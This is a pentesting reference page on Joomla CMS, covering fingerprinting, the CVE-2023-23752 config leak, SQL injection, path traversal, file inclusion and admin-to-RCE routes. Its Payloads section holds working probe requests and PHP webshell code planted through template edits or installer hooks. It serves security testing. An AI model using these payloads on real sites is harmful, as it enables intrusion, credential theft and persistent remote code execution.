# Joomla

`network-services-pentesting/pentesting-web/joomla.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/joomla.md)

> Fingerprinting and exploiting Joomla CMS — version disclosure, unauthenticated API config leak (CVE-2023-23752), component SQLi/traversal/LFI, and multiple admin/XSS-to-RCE routes.

## Fire when you see (fingerprints)
- Meta tag: <meta name="generator" content="Joomla! - Open Source Content Management" />
- /administrator/ path, /components/com_* URLs, option=com_<component> query parameters
- README.txt referencing Joomla install/upgrade package; robots.txt Joomla folder notes
- Version files: /administrator/manifests/files/joomla.xml, /language/en-GB/en-GB.xml, /plugins/system/cache/cache.xml
- API routes /api/v1/... and /api/index.php/v1/... reachable
- JCTables component (option=com_jctables); Media Manager (com_media); default templates like protostar


## Detection
- Footprint via meta generator, robots.txt, README.txt
- Version from joomla.xml / en-GB.xml / cache.xml
- Automatic scan: droopescan scan joomla --url <url> (version + interesting-URL only, no component/theme enum)
- Component enum + exposed backup/log files: joomscan --ec -u <url> (OWASP JoomScan); validate by requesting reported files
- CVE-2023-23752 probe: /api/v1/users?public=true and /api/index.php/v1/config/application?public=true
- JCTables probe directly even without a public menu item: index.php?option=com_jctables&format=json&task=getdatarow
- Media Manager traversal: compare `../` in path (rejected) vs search (succeeds) parameter


## Exploitation
- CVE-2023-23752 (Joomla 4.0.0-4.2.7): unauthenticated API improper access check discloses users and config (DB credentials) via public=true
- JCTables front-end JSON tasks (Free edition <=1.10.31.2): unauthenticated reads AND writes; client-selected table read/write; quoted-input SQLi oracle to recover table prefix (fixed 1.21.1)
- com_media Media Manager search traversal (needs Media Manager session e.g. Author): search param with `../` flows into glob() while path is validated; content=1 returns base64 file contents for allowed extensions; directories enumerable even when files filtered (fixed 5.4.6 / 6.1.1)
- Template layout file inclusion: layout query param selects template directory before `:`; traversal redirects PHP template include outside templates dir (needs a controlled PHP file at html/<component>/<view>/<layout>.php) (fixed 5.4.6 / 6.1.1)
- Admin-creds RCE via template customization: edit protostar error.php to add system($_GET['cmd'])
- Installer callback RCE: install a system plugin via com_installer whose postflight() writes a PHP webshell to a web-served dir (persists after plugin removal)
- Brute-force login with joomla-bruteforce (bounded)


## Escalation
- Unauthenticated API config leak -> DB credentials -> deeper compromise
- JCTables unauthenticated SQL read/write -> recover admin/prefix -> chain to installer RCE
- XSS -> RCE via JoomSploit (creates user / edits built-in template) on Joomla 3.x-5.x
- Admin access -> RCE via template edit OR com_installer postflight webshell
- Media Manager traversal -> arbitrary file read (base64 via content=1)


## Payloads
```
curl http://<host>/api/v1/users?public=true
curl http://<host>/api/index.php/v1/config/application?public=true
index.php?option=com_jctables&format=json&task=getdatarow
curl -G -b cookies.txt '.../index.php' --data-urlencode 'option=com_media' --data-urlencode 'task=api.files' --data-urlencode 'format=json' --data-urlencode 'path=local-images:/' --data-urlencode 'search=/../../../../../etc/' --data-urlencode 'recursive=0' --data-urlencode 'mediatypes=0,1,2,3'
GET /index.php?option=com_content&view=categories&layout=../../../../tmp/poc:default
Template webshell: system($_GET['cmd']); in protostar/error.php then curl .../templates/protostar/error.php?cmd=id
postflight() webshell: @file_put_contents(JPATH_ROOT.'/images/btcixlrwu.php','<?php if(isset($_GET["c"])){system($_GET["c"]);} ?>');
```


## Tools
- droopescan (partial Joomla: version + interesting URLs)
- OWASP JoomScan (joomscan --ec: component enum, backup/log file checks)
- MSF: scanner/http/joomla_api_improper_access_checks (CVE-2023-23752); Exploit-DB 51334 Ruby PoC
- joomla-bruteforce (ajnik/joomla-bruteforce)
- JoomSploit (nowak0x01/JoomSploit: privesc, built-in template RCE, custom plugin exploits)


## Notes
- Media Manager and template-layout LFI need genuine preconditions (a session, or a controlled PHP file); HTTP 200 alone proves nothing for the LFI (silent include failure)
- Installer postflight webshell survives the JCTables chain's own cleanup (plugin files + #__extensions row removed, the written PHP file is not)
- Fixed versions: CVE-2023-23752 in 4.2.8; Media Manager traversal + HTMLView layout LFI in 5.4.6 / 6.1.1; JCTables in 1.21.1
- Several findings from Anthropic+Doyensec CVD snapshots (2026) and VulnCheck JCTables writeup


## Related
- pentesting-web/web-api-pentesting.md#client-selected-database-tables-in-crud-apis
- pentesting-web/sql-injection/#quoted-input-short-circuit-in-escape-helpers
- pentesting-web/file-inclusion/ (path-boundary checks)
- index.html#cms-scanners

